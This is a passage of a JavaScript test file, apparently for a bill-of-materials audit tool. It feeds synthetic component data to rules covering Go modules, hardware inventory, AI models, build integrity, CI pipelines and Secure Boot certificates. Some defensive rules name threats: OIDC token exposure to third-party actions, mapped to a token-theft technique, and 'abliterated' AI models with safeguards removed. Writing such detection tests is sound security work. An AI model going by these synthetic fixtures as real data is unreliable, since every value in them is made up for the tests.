    assert.strictEqual(findings.length, 1);
    assert.strictEqual(findings[0].ruleId, "CARGO-SEC-005");
  });

  await it("should detect Golem crypto data-flow evidence (GOLEM-SEC-002)", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "GOLEM-SEC-002");
    assert.ok(rule, "GOLEM-SEC-002 rule should exist");

    const bom = makeBom([
      makeComponent("github.com/acme/app", "1.0.0", [
        ["cdx:golem:cryptoDataFlow", "true"],
        ["cdx:golem:cryptoDataFlowCategories", "http-input->crypto"],
        ["cdx:golem:cryptoDataFlowRuleId", "GOLEM-DATAFLOW-CRYPTO-MATERIAL"],
        ["cdx:golem:cryptoDataFlowTaintKinds", "crypto,user-input"],
      ]),
    ]);

    const findings = await evaluateRule(rule, bom);
    assert.ok(findings.length > 0, "Should detect Golem crypto flow");
    assert.strictEqual(findings[0].ruleId, "GOLEM-SEC-002");
    assert.strictEqual(findings[0].severity, "low");
  });

  await it("should detect Golem crypto findings (GOLEM-SEC-003)", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "GOLEM-SEC-003");
    assert.ok(rule, "GOLEM-SEC-003 rule should exist");

    const bom = makeBom([
      makeComponent("github.com/acme/crypto", "1.0.0", [
        ["cdx:golem:cryptoFinding", "GOLEM-CRYPTO-WEAK-MD5"],
        ["cdx:golem:cryptoFindingSeverity", "high"],
        ["cdx:golem:cryptoAlgorithm", "md5"],
      ]),
    ]);

    const findings = await evaluateRule(rule, bom);
    assert.ok(findings.length > 0, "Should detect Golem crypto finding");
    assert.strictEqual(findings[0].ruleId, "GOLEM-SEC-003");
    assert.strictEqual(findings[0].severity, "low");
  });

  await it("should detect local Go replacements (GOLEM-SEC-004)", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "GOLEM-SEC-004");
    assert.ok(rule, "GOLEM-SEC-004 rule should exist");

    const bom = makeBom([
      makeComponent("github.com/acme/local", "1.0.0", [
        ["cdx:golem:localReplacement", "true"],
        ["cdx:golem:replacementModule", "../local"],
        ["cdx:golem:modulePath", "github.com/acme/local"],
      ]),
    ]);

    const findings = await evaluateRule(rule, bom);
    assert.ok(findings.length > 0, "Should detect local replacement");
    assert.strictEqual(findings[0].ruleId, "GOLEM-SEC-004");
    assert.strictEqual(findings[0].severity, "low");
  });

  await it("should detect Golem native code boundaries (GOLEM-PERF-001)", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "GOLEM-PERF-001");
    assert.ok(rule, "GOLEM-PERF-001 rule should exist");

    const bom = makeBom([]);
    bom.metadata.component.properties = [
      { name: "cdx:golem:nativeArtifactCount", value: "2" },
      { name: "cdx:golem:nativeArtifactKinds", value: "cgo,assembly" },
    ];

    const findings = await evaluateRule(rule, bom);
    assert.ok(findings.length > 0, "Should detect Golem native boundary");
    assert.strictEqual(findings[0].ruleId, "GOLEM-PERF-001");
    assert.strictEqual(findings[0].severity, "low");
  });

  await it("should detect Golem generated or embedded build inputs (GOLEM-PERF-002)", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "GOLEM-PERF-002");
    assert.ok(rule, "GOLEM-PERF-002 rule should exist");

    const bom = makeBom([]);
    bom.metadata.component.properties = [
      { name: "cdx:golem:nativeArtifactCount", value: "1" },
      { name: "cdx:golem:goGenerateCount", value: "1" },
      { name: "cdx:golem:goEmbedCount", value: "0" },
    ];

    const findings = await evaluateRule(rule, bom);
    assert.ok(findings.length > 0, "Should detect Golem build surface");
    assert.strictEqual(findings[0].ruleId, "GOLEM-PERF-002");
    assert.strictEqual(findings[0].severity, "low");
  });

  await it("should detect truncated Golem data-flow evidence (GOLEM-PERF-003)", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "GOLEM-PERF-003");
    assert.ok(rule, "GOLEM-PERF-003 rule should exist");

    const bom = makeBom([]);
    bom.metadata.component.properties = [
      { name: "cdx:golem:dataFlowTruncated", value: "true" },
      { name: "cdx:golem:dataFlowTruncationReasons", value: "max-slices" },
      { name: "cdx:golem:dataFlowSliceCount", value: "250" },
    ];

    const findings = await evaluateRule(rule, bom);
    assert.ok(findings.length > 0, "Should detect truncated data-flow");
    assert.strictEqual(findings[0].ruleId, "GOLEM-PERF-003");
    assert.strictEqual(findings[0].severity, "low");
  });

  await it("should detect private Go module candidates (GOLEM-COMP-001)", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "GOLEM-COMP-001");
    assert.ok(rule, "GOLEM-COMP-001 rule should exist");

    const bom = makeBom([
      makeComponent("internal.example.com/platform/auth", "1.0.0", [
        ["cdx:golem:privateModuleCandidate", "true"],
        ["cdx:golem:modulePath", "internal.example.com/platform/auth"],
        ["cdx:golem:usageScopes", "runtime"],
      ]),
    ]);

    const findings = await evaluateRule(rule, bom);
    assert.ok(findings.length > 0, "Should detect private module candidate");
    assert.strictEqual(findings[0].ruleId, "GOLEM-COMP-001");
    assert.strictEqual(findings[0].severity, "low");
  });

  await it("should detect vendored Go modules without license evidence (GOLEM-COMP-002)", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "GOLEM-COMP-002");
    assert.ok(rule, "GOLEM-COMP-002 rule should exist");

    const bom = makeBom([
      makeComponent("github.com/acme/vendor-only", "1.0.0", [
        ["cdx:golem:vendored", "true"],
        ["cdx:golem:licenseFileCount", "0"],
      ]),
    ]);

    const findings = await evaluateRule(rule, bom);
    assert.ok(
      findings.length > 0,
      "Should detect missing vendored license evidence",
    );
    assert.strictEqual(findings[0].ruleId, "GOLEM-COMP-002");
    assert.strictEqual(findings[0].severity, "medium");
  });

  await it("should detect Go module exclude directives (GOLEM-COMP-003)", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "GOLEM-COMP-003");
    assert.ok(rule, "GOLEM-COMP-003 rule should exist");

    const bom = makeBom([]);
    bom.metadata.component.properties = [
      { name: "cdx:golem:goModExcludeCount", value: "1" },
      { name: "cdx:golem:excludeModule", value: "github.com/acme/unsafe" },
    ];

    const findings = await evaluateRule(rule, bom);
    assert.ok(findings.length > 0, "Should detect go.mod excludes");
    assert.strictEqual(findings[0].ruleId, "GOLEM-COMP-003");
    assert.strictEqual(findings[0].severity, "low");
  });

  await it("should detect HBOM security findings from synthetic device inventory", async () => {
    const bom = makeHbomBom(
      [
        makeHbomComponent("Main SSD", "storage", [
          ["cdx:hbom:isEncrypted", "false"],
          ["cdx:hbom:deviceSerial", "ABC123456789"],
        ]),
        makeHbomComponent("wifi0", "wireless-adapter", [
          ["cdx:hbom:connected", "true"],
          ["cdx:hbom:securityMode", "open"],
        ]),
        makeHbomComponent("USB Stick", "storage-volume", [
          ["cdx:hbom:isRemovable", "true"],
          ["cdx:hbom:isLocked", "false"],
        ]),
        makeHbomComponent("USB4 Dock", "bus", [
          ["cdx:hbom:securityLevel", "none"],
          ["cdx:hbom:iommuProtection", "false"],
          ["cdx:hbom:policy", "auto"],
        ]),
        makeHbomComponent("LTE Modem", "modem", [
          ["cdx:hbom:imei", "490154203237518"],
          ["cdx:hbom:ownNumbers", "+15551234567"],
        ]),
      ],
      [
        ["cdx:hbom:platform", "linux"],
        ["cdx:hbom:architecture", "amd64"],
        ["cdx:hbom:identifierPolicy", "full"],
        ["cdx:hbom:serialNumber", "HOST-SERIAL-001"],
      ],
      [["cdx:hbom:collectorProfile", "linux-amd64"]],
    );

    const findings = await auditBom(bom, {
      bomAuditCategories: "hbom-security",
    });
    const ruleIds = new Set(findings.map((finding) => finding.ruleId));

    assert.ok(ruleIds.has("HBS-001"));
    assert.ok(ruleIds.has("HBS-002"));
    assert.ok(ruleIds.has("HBS-003"));
    assert.ok(ruleIds.has("HBS-004"));
    assert.ok(ruleIds.has("HBS-005"));
    assert.ok(ruleIds.has("HBS-006"));
  });

  await it("should detect HBOM performance findings from synthetic device inventory", async () => {
    const bom = makeHbomBom([
      makeHbomComponent("rootfs", "storage-volume", [
        ["cdx:hbom:capacityBytes", "1000"],
        ["cdx:hbom:freeBytes", "100"],
      ]),
      makeHbomComponent("nvme0", "storage", [
        ["cdx:hbom:wearPercentageUsed", "91"],
        ["cdx:hbom:smartStatus", "Failing"],
      ]),
      makeHbomComponent("CPU Thermal Zone", "thermal-zone", [
        ["cdx:hbom:temperatureCelsius", "92"],
      ]),
      makeHbomComponent("Battery", "power", [
        ["cdx:hbom:maximumCapacity", "71%"],
        ["cdx:hbom:cycleCount", "1204"],
        ["cdx:hbom:designCapacityPercent", "62"],
      ]),
      makeHbomComponent("eth0", "network-interface", [
        ["cdx:hbom:operState", "up"],
        ["cdx:hbom:duplex", "half"],
        ["cdx:hbom:speedMbps", "100"],
      ]),
      makeHbomComponent("DIMM Bank", "memory", [
        ["cdx:hbom:sizeBytes", "1000"],
        ["cdx:hbom:memoryOnlineSize", "800"],
      ]),
      makeHbomComponent("USB Camera", "usb-device", [
        ["cdx:hbom:currentRequired", "900"],
        ["cdx:hbom:currentAvailable", "500"],
      ]),
      makeHbomComponent("LTE Modem", "modem", [
        ["cdx:hbom:signalQuality", "18"],
        ["cdx:hbom:operatorName", "ExampleTel"],
      ]),
    ]);

    const findings = await auditBom(bom, {
      bomAuditCategories: "hbom-performance",
    });
    const ruleIds = new Set(findings.map((finding) => finding.ruleId));

    assert.ok(ruleIds.has("HBP-001"));
    assert.ok(ruleIds.has("HBP-002"));
    assert.ok(ruleIds.has("HBP-003"));
    assert.ok(ruleIds.has("HBP-004"));
    assert.ok(ruleIds.has("HBP-005"));
    assert.ok(ruleIds.has("HBP-006"));
    assert.ok(ruleIds.has("HBP-007"));
    assert.ok(ruleIds.has("HBP-008"));
    assert.ok(ruleIds.has("HBP-009"));
  });

  await it("should detect HBOM compliance findings from synthetic device inventory", async () => {
    const bom = makeHbomBom(
      [
        makeHbomComponent("rootfs", "storage-volume", [
          ["cdx:hbom:capacityBytes", "1000"],
        ]),
        makeHbomComponent("HDMI-A-1", "display-connector", [
          ["cdx:hbom:displayConnectorType", "HDMI-A"],
        ]),
      ],
      [
        ["cdx:hbom:platform", "linux"],
        ["cdx:hbom:identifierPolicy", "full"],
      ],
      [
        ["cdx:hbom:collectorProfile", "linux-amd64"],
        ["cdx:hbom:analysis:missingCommandCount", "2"],
        ["cdx:hbom:analysis:missingCommands", "lspci,lsusb"],
        [
          "cdx:hbom:analysis:missingCommandIds",
          "fwupdmgr-devices-json,edid-decode",
        ],
        ["cdx:hbom:analysis:installHintCount", "2"],
        ["cdx:hbom:analysis:permissionDeniedCount", "1"],
        ["cdx:hbom:analysis:permissionDeniedCommands", "drm_info"],
        [
          "cdx:hbom:analysis:permissionDeniedIds",
          "dmidecode-firmware-board,drm-info-json",
        ],
        ["cdx:hbom:analysis:privilegeHintCount", "1"],
        ["cdx:hbom:analysis:requiresPrivileged", "true"],
      ],
    );

    const findings = await auditBom(bom, {
      bomAuditCategories: "hbom-compliance",
    });
    const ruleIds = new Set(findings.map((finding) => finding.ruleId));

    assert.ok(ruleIds.has("HBC-001"));
    assert.ok(ruleIds.has("HBC-002"));
    assert.ok(ruleIds.has("HBC-003"));
    assert.ok(ruleIds.has("HBC-004"));
    assert.ok(ruleIds.has("HBC-005"));
    assert.ok(ruleIds.has("HBC-006"));
    assert.ok(ruleIds.has("HBC-007"));
    assert.ok(ruleIds.has("HBC-008"));
    assert.ok(ruleIds.has("HBC-009"));
    assert.ok(ruleIds.has("HBC-010"));
  });

  await it("should not flag redacted-by-default HBOM identifier policy as a compliance finding", async () => {
    const bom = makeHbomBom(
      [],
      [
        ["cdx:hbom:platform", "darwin"],
        ["cdx:hbom:architecture", "arm64"],
        ["cdx:hbom:identifierPolicy", "redacted-by-default"],
        ["cdx:hbom:serialNumber", "redacted:serialNumber"],
      ],
      [
        ["cdx:hbom:collectorProfile", "darwin-arm64"],
        ["cdx:hbom:evidence:commandCount", "1"],
        ["cdx:hbom:evidence:command", "system_profiler"],
      ],
    );

    const findings = await auditBom(bom, {
      bomAuditCategories: "hbom-compliance",
    });

    assert.ok(
      !findings.some((finding) => finding.ruleId === "HBC-005"),
      "redacted-by-default should not trigger HBC-005",
    );
  });

  await it("should not flag HBOM collector evidence as incomplete when BOM command evidence is present", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "HBC-003");

    const bom = makeHbomBom(
      [],
      [
        ["cdx:hbom:platform", "darwin"],
        ["cdx:hbom:architecture", "arm64"],
        ["cdx:hbom:identifierPolicy", "redacted-by-default"],
      ],
      [
        ["cdx:hbom:collectorProfile", "darwin-arm64"],
        ["cdx:hbom:evidence:commandCount", "2"],
        [
          "cdx:hbom:evidence:command",
          "system-profiler-json|platform|/usr/sbin/system_profiler SPHardwareDataType -json",
        ],
        [
          "cdx:hbom:evidence:command",
          "battery-status|power|/usr/bin/pmset -g batt",
        ],
      ],
    );

    const findings = await evaluateRule(rule, bom);
    assert.strictEqual(findings.length, 0);
  });

  await it("should detect HBOM command diagnostics for missing utilities and permission-denied enrichments", async () => {
    const rules = await builtInRules();
    const missingCommandsRule = rules.find((r) => r.id === "HBC-006");
    const permissionDeniedRule = rules.find((r) => r.id === "HBC-007");
    const firmwareRule = rules.find((r) => r.id === "HBC-008");
    const boardRule = rules.find((r) => r.id === "HBC-009");
    const displayRule = rules.find((r) => r.id === "HBC-010");

    const bom = makeHbomBom(
      [
        makeHbomComponent("eDP-1", "display-connector", [
          ["cdx:hbom:displayConnectorType", "eDP"],
        ]),
      ],
      [
        ["cdx:hbom:platform", "linux"],
        ["cdx:hbom:architecture", "amd64"],
      ],
      [
        ["cdx:hbom:collectorProfile", "linux-amd64-v1"],
        ["cdx:hbom:analysis:missingCommandCount", "1"],
        ["cdx:hbom:analysis:missingCommands", "lsusb"],
        [
          "cdx:hbom:analysis:missingCommandIds",
          "fwupdmgr-devices-json,edid-decode",
        ],
        ["cdx:hbom:analysis:permissionDeniedCount", "1"],
        ["cdx:hbom:analysis:permissionDeniedCommands", "drm_info"],
        [
          "cdx:hbom:analysis:permissionDeniedIds",
          "dmidecode-firmware-board,drm-info-json",
        ],
        ["cdx:hbom:analysis:requiresPrivileged", "true"],
      ],
    );

    const missingCommandsFindings = await evaluateRule(
      missingCommandsRule,
      bom,
    );
    const permissionDeniedFindings = await evaluateRule(
      permissionDeniedRule,
      bom,
    );
    const firmwareFindings = await evaluateRule(firmwareRule, bom);
    const boardFindings = await evaluateRule(boardRule, bom);
    const displayFindings = await evaluateRule(displayRule, bom);

    assert.strictEqual(missingCommandsFindings.length, 1);
    assert.strictEqual(missingCommandsFindings[0].ruleId, "HBC-006");
    assert.strictEqual(permissionDeniedFindings.length, 1);
    assert.strictEqual(permissionDeniedFindings[0].ruleId, "HBC-007");
    assert.strictEqual(firmwareFindings.length, 1);
    assert.strictEqual(firmwareFindings[0].ruleId, "HBC-008");
    assert.strictEqual(boardFindings.length, 1);
    assert.strictEqual(boardFindings[0].ruleId, "HBC-009");
    assert.strictEqual(displayFindings.length, 1);
    assert.strictEqual(displayFindings[0].ruleId, "HBC-010");
  });

  await it("should not flag redacted HBOM identifiers for the raw-identifier exposure rule", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "HBS-004");

    const bom = makeHbomBom(
      [
        makeHbomComponent("wifi0", "network-interface", [
          ["cdx:hbom:macAddress", "redacted:macAddress"],
        ]),
      ],
      [
        ["cdx:hbom:platform", "darwin"],
        ["cdx:hbom:architecture", "arm64"],
        ["cdx:hbom:identifierPolicy", "redacted-by-default"],
        ["cdx:hbom:serialNumber", "redacted:serialNumber"],
        ["cdx:hbom:platformUuid", "redacted:platformUuid"],
      ],
      [["cdx:hbom:collectorProfile", "darwin-arm64"]],
    );

    const findings = await evaluateRule(rule, bom);
    assert.strictEqual(findings.length, 0);
  });

  await it("should not flag redacted modem identifiers for the cellular exposure rule", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "HBS-006");

    const bom = makeHbomBom(
      [
        makeHbomComponent("LTE Modem", "modem", [
          ["cdx:hbom:imei", "redacted:imei"],
          ["cdx:hbom:ownNumbers", "redacted:ownNumbers"],
        ]),
      ],
      [["cdx:hbom:identifierPolicy", "redacted-by-default"]],
    );

    const findings = await evaluateRule(rule, bom);
    assert.strictEqual(findings.length, 0);
  });

  await it("should not flag healthy storage telemetry for the degraded-storage HBOM rule", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "HBP-002");

    const bom = makeHbomBom([
      makeHbomComponent("nvme0", "storage", [
        ["cdx:hbom:wearPercentageUsed", "12"],
        ["cdx:hbom:smartStatus", "ok"],
      ]),
    ]);

    const findings = await evaluateRule(rule, bom);
    assert.strictEqual(findings.length, 0);
  });

  await it("should safely handle human-readable online memory size values for the HBOM memory rule", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "HBP-006");

    const bom = makeHbomBom([
      makeHbomComponent("System Memory", "memory", [
        ["cdx:hbom:sizeBytes", "32899006464"],
        ["cdx:hbom:memoryOnlineSize", "32 GB"],
      ]),
    ]);

    const findings = await evaluateRule(rule, bom);
    assert.strictEqual(findings.length, 0);
  });

  await it("should expand the hbom alias to all HBOM audit categories", async () => {
    const bom = makeHbomBom(
      [
        makeHbomComponent("Main SSD", "storage", [
          ["cdx:hbom:isEncrypted", "false"],
          ["cdx:hbom:wearPercentageUsed", "90"],
        ]),
      ],
      [
        ["cdx:hbom:platform", "linux"],
        ["cdx:hbom:identifierPolicy", "full"],
      ],
      [["cdx:hbom:collectorProfile", "linux-amd64"]],
    );

    const findings = await auditBom(bom, {
      bomAuditCategories: "hbom",
    });
    const categories = new Set(findings.map((finding) => finding.category));

    assert.ok(categories.has("hbom-security"));
    assert.ok(categories.has("hbom-performance"));
    assert.ok(categories.has("hbom-compliance"));
  });

  await it("should detect shipped prompt config files in build BOMs (AIG-001)", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "AIG-001");
    assert.ok(rule, "AIG-001 rule should exist");

    const bom = makeBom([
      {
        "bom-ref": "file:/repo/prompts/release-prompt.yaml",
        name: "release-prompt.yaml",
        type: "file",
        properties: [
          {
            name: "internal:SrcFile",
            value: "/repo/prompts/release-prompt.yaml",
          },
          { name: "cdx:file:kind", value: "prompt-config-file" },
          { name: "cdx:ai:source", value: "prompt-config" },
        ],
      },
    ]);
    bom.metadata.lifecycles = [{ phase: "build" }];

    const findings = await evaluateRule(rule, bom);
    assert.ok(findings.length > 0, "Should detect shipped prompt config");
    assert.strictEqual(findings[0].severity, "medium");
    assert.ok(findings[0].standards?.["eu-ai-act"]?.length);
  });

  await it("should detect AI services with implicit model selection (AIG-002)", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "AIG-002");
    assert.ok(rule, "AIG-002 rule should exist");

    const bom = makeBom(
      [],
      [],
      [],
      [
        makeAiService("openai", "latest", "https://api.openai.com/v1", [
          ["cdx:ai:provider", "openai"],
          ["cdx:ai:modelSelection", "implicit"],
          ["cdx:ai:modelCount", "0"],
          ["cdx:ai:deployment", "remote"],
          ["cdx:ai:source", "source-import"],
        ]),
      ],
    );

    const findings = await evaluateRule(rule, bom);
    assert.ok(findings.length > 0, "Should detect implicit model selection");
    assert.strictEqual(findings[0].severity, "medium");
  });

  await it("should detect insecure remote AI endpoints (AIS-001)", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "AIS-001");
    assert.ok(rule, "AIS-001 rule should exist");

    const bom = makeBom(
      [],
      [],
      [],
      [
        makeAiService("openai-proxy", "latest", "http://proxy.example.com/v1", [
          ["cdx:ai:provider", "openai-compatible"],
          ["cdx:ai:modelSelection", "explicit"],
          ["cdx:ai:modelCount", "1"],
          ["cdx:ai:deployment", "remote"],
          ["cdx:ai:transportSecurity", "insecure-http"],
        ]),
      ],
    );

    const findings = await evaluateRule(rule, bom);
    assert.ok(findings.length > 0, "Should detect insecure AI transport");
    assert.strictEqual(findings[0].severity, "high");
  });

  await it("should detect large local AI context windows (AIP-001)", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "AIP-001");
    assert.ok(rule, "AIP-001 rule should exist");

    const bom = makeBom([
      makeAiModel("llama3-70b", "1.0.0", [
        ["cdx:ai:runtime", "ollama"],
        ["cdx:ai:contextWindow", "131072"],
        ["cdx:ai:artifactFormat", "modelfile"],
      ]),
    ]);

    const findings = await evaluateRule(rule, bom);
    assert.ok(findings.length > 0, "Should detect large local context window");
    assert.strictEqual(findings[0].severity, "medium");
  });

  await it("should detect large local AI models missing quantization metadata (AIP-002)", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "AIP-002");
    assert.ok(rule, "AIP-002 rule should exist");

    const bom = makeBom([
      makeAiModel("local-llama3-8b", "1.0.0", [
        ["cdx:ai:source", "local-artifact"],
        ["cdx:ai:runtime", "llama.cpp"],
        ["cdx:ai:parameterCount", "8000000000"],
      ]),
    ]);

    const findings = await evaluateRule(rule, bom);
    assert.ok(findings.length > 0, "Should detect missing quantization");
    assert.strictEqual(findings[0].severity, "medium");
  });

  await it("evaluates AIP-001 when a local model has no context window", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "AIP-001");
    assert.ok(rule, "AIP-001 rule should exist");

    const bom = makeBom([
      makeAiModel("bare-llama", "1.0.0", [["cdx:ai:runtime", "ollama"]]),
      makeAiModel("wordy-llama", "1.0.0", [
        ["cdx:ai:runtime", "ollama"],
        ["cdx:ai:contextWindow", "large"],
      ]),
      makeAiModel("small-llama", "1.0.0", [
        ["cdx:ai:runtime", "ollama"],
        ["cdx:ai:contextWindow", "8192"],
      ]),
      makeAiModel("huge-llama", "1.0.0", [
        ["cdx:ai:runtime", "ollama"],
        ["cdx:ai:contextWindow", "262144"],
      ]),
    ]);

    const findings = await evaluateRule(rule, bom);
    assert.strictEqual(
      findings.length,
      1,
      "only the model with a large numeric context window fires",
    );
    assert.strictEqual(findings[0]._match.name, "huge-llama");
  });

  await it("evaluates AIP-002 when a local model has no parameter count", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "AIP-002");
    assert.ok(rule, "AIP-002 rule should exist");

    const bom = makeBom([
      makeAiModel("bare-local", "1.0.0", [
        ["cdx:ai:source", "local-config"],
        ["cdx:ai:runtime", "ollama"],
      ]),
      makeAiModel("wordy-local", "1.0.0", [
        ["cdx:ai:source", "local-artifact"],
        ["cdx:ai:parameterCount", "many"],
      ]),
      makeAiModel("quantized-local", "1.0.0", [
        ["cdx:ai:source", "local-artifact"],
        ["cdx:ai:parameterCount", "8000000000"],
        ["cdx:ai:quantization", "Q4_K_M"],
      ]),
      makeAiModel("large-local", "1.0.0", [
        ["cdx:ai:source", "local-artifact"],
        ["cdx:ai:parameterCount", "8000000000"],
      ]),
    ]);

    const findings = await evaluateRule(rule, bom);
    assert.strictEqual(
      findings.length,
      1,
      "only the large unquantized local model fires",
    );
    assert.strictEqual(findings[0]._match.name, "large-local");
  });

  await it("should detect modified AI model variants (AIG-003)", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "AIG-003");
    assert.ok(rule, "AIG-003 rule should exist");

    const bom = makeBom([
      makeAiModel("DeepSeek-R1-Distill-Qwen-7B", "1.0.0", [
        ["cdx:ai:provider", "huggingface"],
        ["cdx:ai:source", "huggingface-api"],
        ["cdx:ai:variant", "distilled"],
        ["cdx:ai:variant", "quantized"],
      ]),
    ]);

    const findings = await evaluateRule(rule, bom);
    assert.ok(findings.length > 0, "Should detect modified AI model variants");
    assert.strictEqual(findings[0].severity, "medium");
  });

  await it("should detect unlocked or abliterated AI models (AIS-002)", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "AIS-002");
    assert.ok(rule, "AIS-002 rule should exist");

    const bom = makeBom([
      makeAiModel(
        "Llama-3-8B-Abliterated-Unlocked",
        "1.0.0",
        [
          ["cdx:ai:provider", "huggingface"],
          ["cdx:ai:source", "huggingface-api"],
          ["cdx:ai:variant", "abliterated"],
          ["cdx:ai:variant", "unlocked"],
        ],
        {
          pedigree: {
            notes:
              "Hugging Face relation: finetune; model marked unlocked and abliterated",
          },
        },
      ),
    ]);

    const findings = await evaluateRule(rule, bom);
    assert.ok(
      findings.length > 0,
      "Should detect unlocked or abliterated models",
    );
    assert.strictEqual(findings[0].severity, "high");
  });

  await it("should expand the ai-bom alias to AI governance, security, and performance categories", async () => {
    const bom = makeBom(
      [
        makeAiModel("local-llama3-8b", "1.0.0", [
          ["cdx:ai:source", "local-artifact"],
          ["cdx:ai:runtime", "llama.cpp"],
          ["cdx:ai:parameterCount", "8000000000"],
          ["cdx:ai:variant", "distilled"],
        ]),
      ],
      [],
      [],
      [
        makeAiService("openai-proxy", "latest", "http://proxy.example.com/v1", [
          ["cdx:ai:provider", "openai-compatible"],
          ["cdx:ai:modelSelection", "implicit"],
          ["cdx:ai:modelCount", "0"],
          ["cdx:ai:deployment", "remote"],
          ["cdx:ai:transportSecurity", "insecure-http"],
          ["cdx:ai:source", "source-import"],
        ]),
      ],
    );

    const findings = await auditBom(bom, {
      bomAuditCategories: "ai-bom",
    });
    const categories = new Set(findings.map((finding) => finding.category));

    assert.ok(categories.has("ai-governance"));
    assert.ok(categories.has("ai-security"));
    assert.ok(categories.has("ai-performance"));
  });

  await it("should detect Collider packages missing valid wrap hashes (INT-014)", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "INT-014");
    assert.ok(rule, "INT-014 rule should exist");

    const bom = makeBom([
      makeComponent("fast_float", "8.0.2", [
        ["cdx:collider:dependencyKind", "transitive"],
        ["cdx:collider:hasWrapHash", "false"],
        ["cdx:collider:wrapHash", "not-a-sha256"],
        ["cdx:collider:wrapHashInvalid", "true"],
      ]),
    ]);

    const findings = await evaluateRule(rule, bom);
    assert.ok(findings.length > 0, "Should detect missing Collider wrap hash");
    assert.strictEqual(findings[0].ruleId, "INT-014");
    assert.strictEqual(findings[0].severity, "high");
  });

  await it("should detect a Gradle verification metadata digest disagreement (INT-016)", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "INT-016");
    assert.ok(rule, "INT-016 rule should exist");

    const bom = makeBom([
      makeComponent("jackson-databind", "2.17.0", [
        ["cdx:gradle:verificationMethods", "sha256,sha512"],
        ["cdx:gradle:verificationMismatch", "true"],
      ]),
      makeComponent("slf4j-api", "2.0.13", [
        ["cdx:gradle:verificationMethods", "sha256,sha512"],
      ]),
    ]);

    const findings = await evaluateRule(rule, bom);
    assert.strictEqual(findings.length, 1, "Only the mismatch is detected");
    assert.strictEqual(findings[0].ruleId, "INT-016");
    assert.strictEqual(findings[0].severity, "high");
  });

  await it("should detect OIDC token issuance to a non-official action (CI-002)", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "CI-002");
    assert.ok(rule, "CI-002 rule should exist");

    const bom = makeBom(
      [],
      [],
      [
        {
          type: "application",
          name: "deploy-action",
          version: "v1",
          purl: "pkg:github/vendor/deploy-action@v1",
          "bom-ref": "pkg:github/vendor/deploy-action@v1",
          properties: [
            {
              name: "cdx:github:action:uses",
              value: "vendor/deploy-action@v1",
            },
            { name: "cdx:github:workflow:hasIdTokenWrite", value: "true" },
            { name: "cdx:github:job:hasIdTokenWrite", value: "true" },
            { name: "cdx:actions:isOfficial", value: "false" },
            { name: "cdx:actions:isVerified", value: "false" },
          ],
        },
      ],
    );

    const findings = await evaluateRule(rule, bom);
    assert.ok(findings.length > 0, "Should detect third-party OIDC exposure");
    assert.deepStrictEqual(findings[0].attackTechniques, ["T1528"]);
  });

  await it("should detect unauthenticated MCP tool exposure (MCP-001)", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "MCP-001");
    assert.ok(rule, "MCP-001 rule should exist");

    const bom = makeBom(
      [],
      [],
      [],
      [
        {
          "bom-ref": "urn:service:mcp:unsafe-http:1.0.0",
          name: "unsafe-http",
          version: "1.0.0",
          endpoints: ["/mcp-unsafe"],
          authenticated: false,
          properties: [
            { name: "internal:SrcFile", value: "src/unsafe.js" },
            { name: "cdx:mcp:transport", value: "streamable-http" },
            { name: "cdx:mcp:capabilities:tools", value: "true" },
            { name: "cdx:mcp:toolCount", value: "1" },
            { name: "cdx:mcp:officialSdk", value: "false" },
          ],
        },
      ],
    );

    const findings = await evaluateRule(rule, bom);
    assert.ok(findings.length > 0, "Should detect unauthenticated MCP tools");
    assert.strictEqual(findings[0].severity, "critical");
    assert.ok(findings[0].standards?.["owasp-agentic-top-10-2026"]?.length);
    assert.ok(findings[0].standards?.["eu-cra"]?.length);
  });

  await it("should detect revoked Secure Boot certificates (OBOM-LNX-012)", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "OBOM-LNX-012");
    assert.ok(rule, "OBOM-LNX-012 rule should exist");

    const bom = makeBom([
      makeComponent("dbx-entry", "key-id-1", [
        ["cdx:osquery:category", "secureboot_certificates"],
        ["revoked", "1"],
        ["subject", "CN=Legacy Bootloader"],
        ["issuer", "CN=Platform DBX"],
        ["serial", "42"],
      ]),
    ]);

    const findings = await evaluateRule(rule, bom);
    assert.ok(findings.length > 0, "Should detect revoked Secure Boot cert");
    assert.strictEqual(findings[0].severity, "high");
  });

  await it("should detect expiring Secure Boot certificates (OBOM-LNX-013)", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "OBOM-LNX-013");
    assert.ok(rule, "OBOM-LNX-013 rule should exist");

    const bom = makeBom([
      makeComponent("db-entry", "key-id-2", [
        ["cdx:osquery:category", "secureboot_certificates"],
        ["not_valid_after", `${Math.floor(Date.now() / 1000) + 86400}`],
        ["not_valid_before", `${Math.floor(Date.now() / 1000) - 86400}`],
        ["subject", "CN=Current Platform Key"],
        ["issuer", "CN=Firmware CA"],
      ]),
    ]);

